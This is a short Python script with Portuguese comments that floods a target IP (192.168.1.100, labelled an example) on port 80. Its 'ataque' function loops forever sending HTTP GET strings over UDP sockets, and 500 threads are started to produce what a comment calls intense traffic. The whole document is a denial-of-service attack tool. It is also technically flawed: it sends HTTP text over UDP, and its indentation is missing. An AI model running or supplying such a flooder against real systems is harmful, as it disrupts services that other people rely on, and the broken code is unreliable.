import socket
import random
import threading
import time

ip_alvo = "192.168.1.100" # Substitua pelo IP do alvo (exemplo)
porta = 80
mensagens = ["GET / HTTP/1.1\r\nHost: " + ip_alvo + "\r\n\r\n",
"GET /teste HTTP/1.1\r\n\r\n"]

def ataque():
while True:
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
msg = mensagens[random.randint(0, len(mensagens)-1)]
s.sendto(msg.encode(), (ip_alvo, porta))
s.close()

for i in range(500): # 500 threads = tráfego intenso
thread = threading.Thread(target=ataque)
thread.start()
time.sleep(0.01)
